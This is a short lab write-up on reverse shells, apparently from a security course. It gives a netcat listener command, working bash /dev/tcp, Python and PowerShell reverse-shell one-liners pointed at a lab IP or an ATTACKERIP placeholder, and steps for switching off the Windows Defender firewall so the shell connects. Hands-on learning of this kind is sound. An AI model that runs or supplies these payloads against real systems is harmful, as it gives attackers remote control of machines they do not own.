# Reverse Shell
A reverse shell is a shell session established on a connection that is initiated from a remote machine, not from the local host. Attackers who successfully exploit a remote command execution vulnerability can use a reverse shell to obtain an interactive shell session on the target machine and continue their attack.
## Listener
* For this lab, we used Netcat (NC) on our Linux machine as the listener. 
  * `nc -nlv -p 4449`
  * `-n` numeric-only IP addresses, no DNS
  * `-l` listen mode, for inbound connects
  * `-v` verbose [use twice to be more verbose]
  * `-p` port
## Target
* You can use a simple bash command to send the request to the listener
  * `/bin/sh | nc <address> <port>`
* For this lab I created a bash script and uploaded it to the server. The code in the script was:
  * `/bin/bash -i >& /dev/tcp/10.0.99.132/4449 0>&1`
* I also used a python one-liner:
  * `python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.0",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'`
* For our Windows machine I used the following in CMD:
  * `powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`
## Windows Defender
* For Windows, the reverse shell does not work if Windows defender is running. 
* To turn it off:
  * Select the Start button > Settings > Update & Security > Windows Security and then Firewall & network protection. Open Windows Security settings.
  * Under Microsoft Defender Firewall, switch the setting to "OFF"
  * Restart machine
# Reflection
This lab was a great lesson on how to circumvent firewalls blocking remote shells by using a reverse shell. The execution was super simple in all of the examples that we tried. However, in the future, I would like to learn how to create a reverse shell that truly circumvents Windows defender. In this lab, we turned off Windows defender so we did not have to deal with it. I would love to look further into exploits for Windows 10 Windows defender. 
